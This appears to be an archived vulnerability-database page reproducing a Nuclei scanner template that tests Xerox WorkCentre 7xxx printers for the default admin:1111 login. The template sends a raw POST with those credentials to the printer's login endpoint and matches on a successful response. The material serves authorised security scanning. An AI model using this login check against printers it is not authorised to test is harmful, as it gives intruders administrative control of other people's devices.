---
title: 'xerox7-default-login: Xerox WorkCentre 7xxx Printer Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Xerox WorkCentre 7xxx Printer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xerox/xerox7-default-login.yaml
biupoc_url: https://poc.biu.life/ti/zjXGeP6TSe4XbonNf5QQMMvDq5kxZrD8gjfL56mwFhVt6EkBPqfI7QS9KJcvxBONPMQPMnOs3Z6nq0-IyVF9YMfQijZqbvq-tpYr1aCbIlPI
references:
- https://www.support.xerox.com/en-us/article/KB0136271
- https://www.support.xerox.com/en-us/article/en/1337191
- https://www.support.xerox.com/en-us/article/KB0029017
- https://www.support.xerox.com/en-us/article/KB0028659
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.reddit.com/r/Xerox/comments/1oiohgb/the_default_administrator_password_centreware/
- https://www.support.xerox.com/en-us/article/KB0235089
- https://www.youtube.com/watch?v=hWTwmZJ603o
- https://www.support.xerox.com/en-us/article/KB0324234
---

# xerox7-default-login: Xerox WorkCentre 7xxx Printer Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zjXGeP6TSe4XbonNf5QQMMvDq5kxZrD8gjfL56mwFhVt6EkBPqfI7QS9KJcvxBONPMQPMnOs3Z6nq0-IyVF9YMfQijZqbvq-tpYr1aCbIlPI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Xerox WorkCentre 7xxx Printer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Xerox WorkCentre 7xxx printer. default admin credentials admin:1111 were discovered.

## PoC

```yaml
id: xerox7-default-login

info:
  name: Xerox WorkCentre 7xxx Printer Default Login
  author: MiroslavSotak
  severity: high
  description: Xerox WorkCentre 7xxx printer. default admin credentials admin:1111 were discovered.
  reference:
    - https://www.support.xerox.com/en-us/article/en/x_wc7556_en-O23530
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: xerox,default-login,intrusive,vuln

http:
  - raw:
      - |
        POST /userpost/xerox.set HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        _fun_function=HTTP_Authenticate_fn&NextPage=%2Fproperties%2Fauthentication%2FluidLogin.php&webUsername={{username}}&webPassword={{password}}&frmaltDomain=default

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - 1111

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - "window.opener.top.location.pathname"
          - "Xerox Corporation"
        condition: and

      - type: word
        part: body
        words:
          - "invalid"
          - "errmsg"
        condition: or
        negative: true
# digest: 4a0a0047304502200f072067f69b3b0cec52c18dd07612b320dde3b61faa1ee9c6107a0c1d50ebf3022100dcecdfa5fa0cac4e477877e3d1f15fe7d127eb4235087e227dd2d543800d94b3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xerox7-default-login-xerox-workcentre-7xxx-printer-default-login.yaml`](../../pocs/2025/2025_xerox7-default-login-xerox-workcentre-7xxx-printer-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xerox/xerox7-default-login.yaml
- https://www.support.xerox.com/en-us/article/KB0136271
- https://www.support.xerox.com/en-us/article/en/1337191
- https://www.support.xerox.com/en-us/article/KB0029017
- https://www.support.xerox.com/en-us/article/KB0028659
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.reddit.com/r/Xerox/comments/1oiohgb/the_default_administrator_password_centreware/
- https://www.support.xerox.com/en-us/article/KB0235089
- https://www.youtube.com/watch?v=hWTwmZJ603o
- https://www.support.xerox.com/en-us/article/KB0324234
